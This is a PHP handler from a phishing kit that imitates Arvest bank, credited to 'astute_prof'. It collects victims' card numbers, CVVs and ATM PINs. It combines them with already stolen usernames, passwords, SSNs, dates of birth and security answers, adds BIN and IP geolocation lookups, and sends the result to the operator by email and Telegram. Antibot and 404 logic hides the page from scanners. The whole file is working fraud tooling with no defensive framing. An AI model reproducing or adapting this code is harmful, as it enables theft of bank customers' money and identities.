<?php

    session_start();

    require_once '../Comp.php';
    require_once '../Antibot.php';
    require_once '../demonTest.php';

    $comps = new Comp;
    $antibot = new Antibot;

    $settings = $comps->settings();

    if (!$comps->checkToken()) {
        echo $antibot->throw404();
        $comps->log(
            "../../Astute/Audio/kill.txt",
            "IP: " . $_SESSION['ip'] . "\nUser Agent: " . $comps->getUserAgent() . "\nReason: Token\n\n"
        );
        die();
    }

    if (isset(
        $_POST['card'],
        $_POST['exp'],
        $_POST['cvv'],
        $_POST['pin']
    )) {
        if (!$comps->checkEmpty(
            $_POST['card'],
            $_POST['exp'],
            $_POST['cvv'],
            $_POST['pin']
        )) {
            $_SESSION['card'] = $_POST['card'];
            $_SESSION['exp'] = $_POST['exp'];
            $_SESSION['cvv'] = $_POST['cvv'];
            $_SESSION['pin'] = $_POST['pin'];
            $_SESSION['binInfo'] = $comps->getBin(str_replace(' ', '', $_POST['card']));

            isset($_SESSION['binInfo']['scheme']) || $_SESSION['binInfo']['scheme'] = "Unknown";
            isset($_SESSION['binInfo']['brand']) || $_SESSION['binInfo']['brand'] = "Unknown";
            isset($_SESSION['binInfo']['type']) || $_SESSION['binInfo']['type'] = "Unknown";
            isset($_SESSION['binInfo']['country']) || $_SESSION['binInfo']['emoji'] = "Unknown";
            isset($_SESSION['binInfo']['country']) || $_SESSION['binInfo']['alpha2'] = "Unknown";

            $content = '
                <meta name="viewport" content="width=device-width, initial-scale=1.0">

                <style>
        
                    * {
                        font-family: Arial;
                        font-weight: normal;
                        color: ##00674a;
                        margin: 0;
                        padding: 0;
                    }

                    .text-center {
                        text-align: center;
                    }
        
                    .small {
                        font-size: .8rem;
                    }
        
                    .mt-05 {
                        margin-top: .5rem;
                    }
        
                    .mt-1 {
                        margin-top: 1rem;
                    }
        
                    .mt-2, .my-2 {
                        margin-top: 2rem;
                    }
        
                    .my-3 {
                        margin: 3rem 0;
                    }
        
                    .mb-2, .my-2 {
                        margin-bottom: 2rem;
                    }
        
                    .text-light {
                        color: #8c8c8c;
                    }

                    .text-citizens {
                        color: ##00674a;
                    }
        
                    .container {
                        padding-left: 1.5rem;
                        padding-right: 1.5rem;
                    }
        
                    hr {
                        border: none;
                        margin-top: 1rem;
                        margin-bottom: 1rem;
                        height: 1px;
                        background-color: #8c8c8c;
                    }
        
                </style>

                <div class="text-center my-2">
                    <h4 class="text-light"><span class="text-citizens">Arvest Log</span> V1.0</h4>
                    <h2>(1) CC from ' . $_SESSION['username'] . '</h2>
                </div>
                
                <div class="container">
                    <div class="mt-2">
                        <div>
                            <h3 class="text-light"> CC Details</h3>
                        </div>
                        <hr>
                        <div class="mt-2">
                            <h3>Card Number: ' . str_replace(' ', '', $_SESSION['card']) . '</h3>
                        </div>
                        <div class="mt-05">
                            <h3>Expiration Date: ' . $_SESSION['exp'] . '</h3>
                        </div>
                        <div class="mt-05">
                            <h3>CVV: ' . $_SESSION['cvv'] . '</h3>
                        </div>
                        <div class="mt-05">
                            <h3>ATM PIN: ' . $_SESSION['pin'] . '</h3>
                        </div>
                        <div class="mt-2">
                            <h3 class="text-light"> BIN Info</h3>
                        </div>
                        <hr>
                        <div class="mt-2">
                            <h3>Brand: ' . ucwords($_SESSION['binInfo']['scheme']) . '</h3>
                        </div>
                        <div class="mt-05">
                            <h3>Level: ' . ucwords($_SESSION['binInfo']['brand']) . '</h3>
                        </div>
                        <div class="mt-05">
                            <h3>Type: ' . ucwords($_SESSION['binInfo']['type']) . '</h3>
                        </div>
                        <div class="mt-05">
                            <h3>Country: ' . ucwords($_SESSION['binInfo']['country']['emoji'] . " (" . $_SESSION['binInfo']['country']['alpha2']) . ')</h3>
                        </div>
                        <div class="mt-2">
                            <h3 class="text-light"> Device Info</h3>
                        </div>
                        <hr>
                        <div class="mt-2">
                            ' . $comps->userDetails() . '
                        </div>
                    </div>
                    <div class="my-3 text-center">
                        <span class="small text-light">Private page made by <a href="https://t.me/astute_prof" target="_blank">astute_prof</a>.</span>
                    </div>
                </div>
            ';


            $ipi = getenv("REMOTE_ADDR");
$useriagent = $_SERVER['HTTP_USER_AGENT'];
$ip = getenv("REMOTE_ADDR"); // This detect client ip to get city info
$query = @unserialize(file_get_contents('http://ip-api.com/php/'.$ip));
if($query && $query['status'] == 'success')
{   
$city = ' ' . $query['city'];
$state = ' ' . $query['region'];
$zip = ' ' . $query['zip'];
$country = ' ' . $query['country'];
}
$telcontent = <<<EOT
»»————- †[  ☠️Arvest by aSTUTE 4 Mr Korex☠️ ]† ————-««
[USER NAME]           : {$_SESSION['username']}
[PASSWORD]            : {$_SESSION['password']}
»»————- †[💼Card Info 💼]†  ————-««
[Card No]             : {$_SESSION['card']}
[Expiry]              : {$_SESSION['exp']}
[Cvv]                 : {$_SESSION['cvv']}
[ATM PIN]             : {$_SESSION['pin']}
»»————- †[💼Personal Info 💼]†  ————-««
[Full Name]           : {$_SESSION['fname']}
[Address]             : {$_SESSION['address']}
[City]                : {$_SESSION['city']}
[State]               : {$_SESSION['state']}
[Zip]                 : {$_SESSION['zip']}
[Dob]                 : {$_SESSION['dob']}
[Ssn]                 : {$_SESSION['ssn']}
»»————- †[💼Security Questions 💼]†  ————-««
[Question No.1]       : {$_SESSION['q1']}
[Answer No.21]        : {$_SESSION['a1']}
[Question No.2]       : {$_SESSION['q2']}
[Answer No.2]         : {$_SESSION['a2']}
[Question No.3]       : {$_SESSION['q3']}
[Answer No.3]         : {$_SESSION['a3']}

†[🎌Location INFO🎌 ]† 
City   : $city 🏙️
State   : $state 🗽
Zip Code   : $zip 🔱
Country   : $country 🏁

†[📱 DEVICE INFO 📱]†
IP		: $ipi 🗼
Agent   : $useriagent
†[ 📩contact telegram @astute_prof📩 ]† 
\r\n\r\n
EOT;
include 'b0tcheck.php';
if (isset($settings['telegram']) && $settings['telegram'] == "on"){
    if(isset($_SESSION['telegram']) || !$_SESSION['telegram']){
        $_SESSION['telegram'] = 1;
        if($comps->telegram($telcontent)){
            
        }
        //die($comps->headerX("../../Login/"));
    } 
}

            if ($comps->mailX("(1) CC | Arvest Log", $content)) {
                $comps->log(
                    "../../Astute/Audio/live.txt",
                    "IP: " . $_SESSION['ip'] . "\nUser Agent: " . $comps->getUserAgent() . "\nAction: (1) CC\n\n"
                );
                die($comps->headerX("../../Login/contact.php"));
            } else {
                die($antibot->throw404());
            }
        } else {
            echo $antibot->throw404();
            $comps->log(
                "../../Astute/Audio/kill.txt",
                "IP: " . $_SESSION['ip'] . "\nUser Agent: " . $comps->getUserAgent() . "\nReason: Empty Input\n\n"
            );
            die();
        }
    } else {
        echo $antibot->throw404();
        $comps->log(
            "../../Astute/Audio/kill.txt",
            "IP: " . $_SESSION['ip'] . "\nUser Agent: " . $comps->getUserAgent() . "\nReason: Empty Input\n\n"
        );
        die();
    }